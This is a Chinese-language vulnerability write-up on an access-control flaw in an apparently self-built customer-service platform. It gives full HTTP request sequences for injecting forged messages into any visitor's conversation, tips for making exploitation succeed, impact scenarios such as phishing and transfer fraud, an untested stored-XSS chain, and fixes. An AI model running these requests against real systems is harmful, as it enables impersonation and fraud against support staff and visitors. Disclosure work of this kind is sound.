# OCS 在线客服中台 `message/send` 写侧越权（token↔vid 不绑定）→ 向任意访客会话注入伪造消息

## 一、适用与前置

- 产品：OCS 在线客服中台（自研，Spring Boot 后端 + nginx，访客端 API 前缀 `/api/v1/v/*`）。
- 公开入口：客服前端页 `https://<host>/#/?key=<cid>` 或 `/index?key=<cid>`，URL 里的 `key` 就是租户 `cid`（公开资源）。
- 攻击者不需要任何账号：`POST /api/v1/v/init` 即签发 `vid` + `tk`。
- 需要知道**目标访客的 vid**。现实获取途径：客服分享的会话链接、访客端 URL 的 `?key=<cid>&vid=<vid>`、Referer、日志/埋点泄露。vid 是雪花 ID（`(毫秒时间戳 << 22) | 序列位`），可预测但稀疏，按时间轴枚举命中率极低，不建议盲扫。
- 本机直连时 curl 必须加 `--noproxy "*"`，否则被系统代理拦成 `CONNECT ... 502`（这是最常见"打不通"的原因，不是目标挂了）。

## 二、口径（三步，最容易踩的坑）

1. `POST /api/v1/v/init` 的 `body.cid` 填 **URL 里的 key**（32 位 hex 一类）；
2. **除 init 外**所有接口的 `body.cid` 与 query 上的 `cid` 必须填 `cp.id`（数字，init 回包 `data.cp.id`）。传 key 会统一返回 `{"code":500,"msg":"操作失败"}`。
3. 鉴权头固定为 `x-v-token: <tk>`，放 header；放 query 或 Cookie 无效。

## 三、双账号对照复现（A = 受害者，B = 攻击者）

### ① A：取 token 并建真实会话（形成可写入的 conId）
```http
POST /api/v1/v/init HTTP/1.1
Host: <api-host>
Content-Type: application/json

{"cid":"<URL 的 key>","vid":"","gid":"<gid>","sa":"<sa>","lang":"zh-cn","pf":"desktop"}
→ 200 {"code":200,"data":{"cp":{"id":"<cp.id>"},"vid":"<vidA>","tk":"<tkA>"}}
```
```http
POST /api/v1/v/bc?cid=<cp.id> HTTP/1.1
Host: <api-host>
Content-Type: application/json
x-v-token: <tkA>

{"cid":"<cp.id>","vid":"<vidA>"}
→ 200 {"code":200,"data":{"id":"<conId>","ats":[{"id":"<客服id>","nn":"<客服昵称>"}]}}
```
> `bc` 对不存在的 vid 会**新建会话并派单给在线客服**，只在确认目标 vid 从未建会话时使用，且不要批量调用。

### ② B：另起一个完全无关的访客，只拿 token（不建会话）
```http
POST /api/v1/v/init HTTP/1.1
Host: <api-host>
Content-Type: application/json

{"cid":"<URL 的 key>","vid":"","gid":"","lang":"zh-cn","pf":"desktop"}
→ 200 {"code":200,"data":{"vid":"<vidB>","tk":"<tkB>"}}
```

### ③ 阴性对照（必做，先证明服务端不是无脑 200）
```http
POST /api/v1/v/message/send?cid=<cp.id> HTTP/1.1
x-v-token: <tkB>
Content-Type: application/json

{"cid":"<cp.id>","vid":"<vidB>","mes":[{"cn":"ctrl-<随机>","tp":0,"mf":1}]}
→ 200 {"code":10005,"data":null,"msg":"访客不存在"}
```
`vidB` 从未建会话 → 被拒。说明服务端**确实**按 vid 查会话，下一步的 200 才是真越权。

### ④ 越权写：B 的 token 写 A 的会话
```http
POST /api/v1/v/message/send?cid=<cp.id> HTTP/1.1
Host: <api-host>
Content-Type: application/json
x-v-token: <tkB>

{"cid":"<cp.id>","vid":"<vidA>","mes":[{"cn":"zz9s1-<随机标记>","tcn":"","mid":"<任意雪花串>","tp":0,"mf":1,"rid":""}]}
→ HTTP/1.1 200 / 126B
{"code":200,"data":[{"ct":"2026-11-06 21:43:26","id":"<新消息id>"}],"msg":"操作成功"}
```
字段名是 `mes`，为**结构化消息对象数组**；`cn` 是消息正文（纯文本），`tp=0`、`mf=1`（访客向），`mid` 为客户端消息 id（实测填任意雪花串即可）。

### ⑤ 读回，确认归属被写成受害者
```http
POST /api/v1/v/message/get?cid=<cp.id> HTTP/1.1
x-v-token: <tkB>

{"cid":"<cp.id>","vid":"<vidA>"}
→ 200 / 1220B
data.mes[] 含 {"id":"<新消息id>","vid":"<vidA>","aid":"<客服id>","conId":"<conId>","cn":"zz9s1-<随机标记>","mf":1,"st":0,"tp":0}
```

## 四、判据

- **阳性**：写接口返回 `{"code":200,"data":[{"id":"<新消息id>","ct":"<时间>"}],"msg":"操作成功"}`，且 `data[].id` 是**本次新生成**的服务端消息 id（不是客户端 `mid`）。
- **归属确认**：换任意 token 调 `/message/get` 读 `vidA`，`data.mes[]` 里该 id 的 `vid` 等于请求 body 的 `vidA`、`aid` 等于目标客服 id、`mf=1`、`st=0` → 落库为「访客 A 本人发出」。
- **阴性对照**：同一 token 向自身无会话的 vid 发送 → `{"code":10005,"msg":"访客不存在"}`。没有这一步就不能断言 200 是越权。
- **交叉验证**（更硬）：两个不同 vid 的 token 分别向第三个 vid 的会话写入，读回各自归属均正确。

## 五、失败时的常见原因

1. `body.cid` 填了 URL 的 `key` → 统一 `{"code":500,"msg":"操作失败"}`，必须填 `cp.id`。
2. `x-v-token` 放 query / Cookie → 401 或未授权。
3. 目标 vid 从未建会话 → `10005 访客不存在`（这不是利用失败，是阴性对照成功；需换成真实存在的 vid，或谨慎用 `bc` 建档）。
4. 少 `Content-Type: application/json` → 参数解析为空，报参数校验错误。
5. 目标前置 ALB/WAF 只放通访客端 `/api/v1/v/*`，客服端 `/api/v1/u/*` 不可达属正常，别误判漏洞不存在。
6. 本机走系统代理 → `CONNECT ... 502`/SSL 错误；加 `--noproxy "*" -k`。
7. 把 `mid` 当成消息 id 去读回 → 找不到；服务端 id 在返回的 `data[].id` 里。

## 六、影响与延伸

- 坐席端按 conId 拉取消息时，注入内容与访客真实发言无法区分 → **钓鱼链接、伪造指令、诱导转账/改单、社工客服**。
- 与读侧 IDOR（同产品 `/api/v1/v/conversation/history`、`/api/v1/v/message/get` 的 vid 越权读）组合：先读目标会话了解上下文/称呼/订单，再以其身份精准伪造，可信度极高。
- 渲染面（离线前端 chunk 静态分析，**未在目标上投 HTML/JS**）：引用回复块为 `domProps:{innerHTML:t._s(t.trope2())}`，visitorInfo 副标题与等待提示同样走 `innerHTML`；消息气泡正文是文本插值。⇒ 若伪造消息被坐席「引用回复」，注入的 HTML 会被渲染，是存储型 XSS 的可行前置；此路径**尚未实测**。

## 七、加固建议

- 服务端从 `x-v-token` 解出 vid 作为唯一身份，忽略或强校验 `body.vid`，`token↔vid` 必须绑定。
- `bc` 对未知 vid 拒绝而非新建会话；写接口加消息长度/频率限制与内容过滤。
- 坐席端所有引用回复/副标题渲染改为文本插值或严格转义。